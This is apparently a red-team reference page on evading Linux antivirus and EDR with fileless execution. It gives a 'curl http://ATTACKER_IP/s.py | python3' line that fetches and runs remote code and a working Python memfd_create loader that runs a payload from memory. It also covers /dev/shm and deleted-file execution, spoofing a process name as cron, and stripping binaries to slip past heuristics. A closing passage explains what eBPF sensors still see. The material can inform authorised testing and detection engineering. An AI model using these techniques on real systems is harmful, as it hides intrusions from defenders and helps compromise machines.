# Linux Evasion — Fileless Execution & Sensor Honesty

Identify AV/EDR via `references/linux-discovery.md` → AV/EDR Identification. Prefer
in-memory execution over writing an ELF that a scanner sees on disk:

- **Interpreter piping** — `curl http://ATTACKER_IP/s.py | python3` or
  `curl ... | bash` — the script never touches disk (stdin execution).
- **memfd_create fileless exec** — create an anonymous in-memory file descriptor and
  execute from it; the binary never appears in the filesystem:
  ```bash
  python3 -c "
  import ctypes, os
  fd = ctypes.CDLL('libc.so.6').memfd_create(b'a', 1)
  os.write(fd, open('/dev/stdin','rb').read())
  os.execve(f'/proc/self/fd/{fd}', ['payload'], os.environ)
  " < payload.elf
  ```
  Also available via dedicated tools (`memfd_create` wrappers in Go/Rust). The payload
  runs from `/proc/self/fd/N` — no filesystem path, no on-disk signature match.
- **Shared-memory exec** — write to `/dev/shm/` (tmpfs, in-memory) and execute; the file
  exists but only in RAM. Less stealthy than `memfd_create` (visible in `/dev/shm/`) but
  simpler; fails where it is mounted `noexec` (`findmnt -no OPTIONS /dev/shm`).
- **Deleted-file exec** — the middle ground: write the ELF to disk,
  `execve` it, then unlink. `/proc/PID/exe` and `lsof` show it as
  `payload (deleted)` — the binary has no filesystem path once running,
  though the marker itself is a well-known IOC.
- **argv[0] spoofing** — bash's `exec -a "/usr/sbin/cron" /tmp/p` renames
  what `ps aux` shows (argv[0]) without touching the binary. `/proc/PID/comm`
  still reports the real name — defeats lazy process-list checks, not
  `/proc`-aware ones.
- **Compile-side hygiene** — static Go/Rust binaries are large but read as
  "dev tooling" to heuristics; *don't* UPX-pack (packers score higher than
  the payload they hide); strip symbols and the build-id (`-ldflags="-s -w"`
  for Go); build paths in binaries leak your container/CI usernames the
  same way a PDB path does on Windows.

eBPF-based sensors (Tracee, Falco, Sysdig) observe syscalls at the kernel
tracepoint layer — the same "kernel callback" row from the layer table applies.
memfd_create and deleted-file exec hide from *filesystem scanning*, not from
`sched_process_exec` events: they reduce signature surface, not existence.
Nothing userland changes that.

Kernel level is different: loaded as root, eBPF programs can also hide processes and files or
filter what a sensor receives, so a sensor's silence is not proof. Read-only, as root:
`bpftool prog list`, `bpftool link list`, `ls /sys/fs/bpf` show what is loaded (the EDR's own, or a
rootkit's unless it hides itself from them); loading anything is out of this reference.
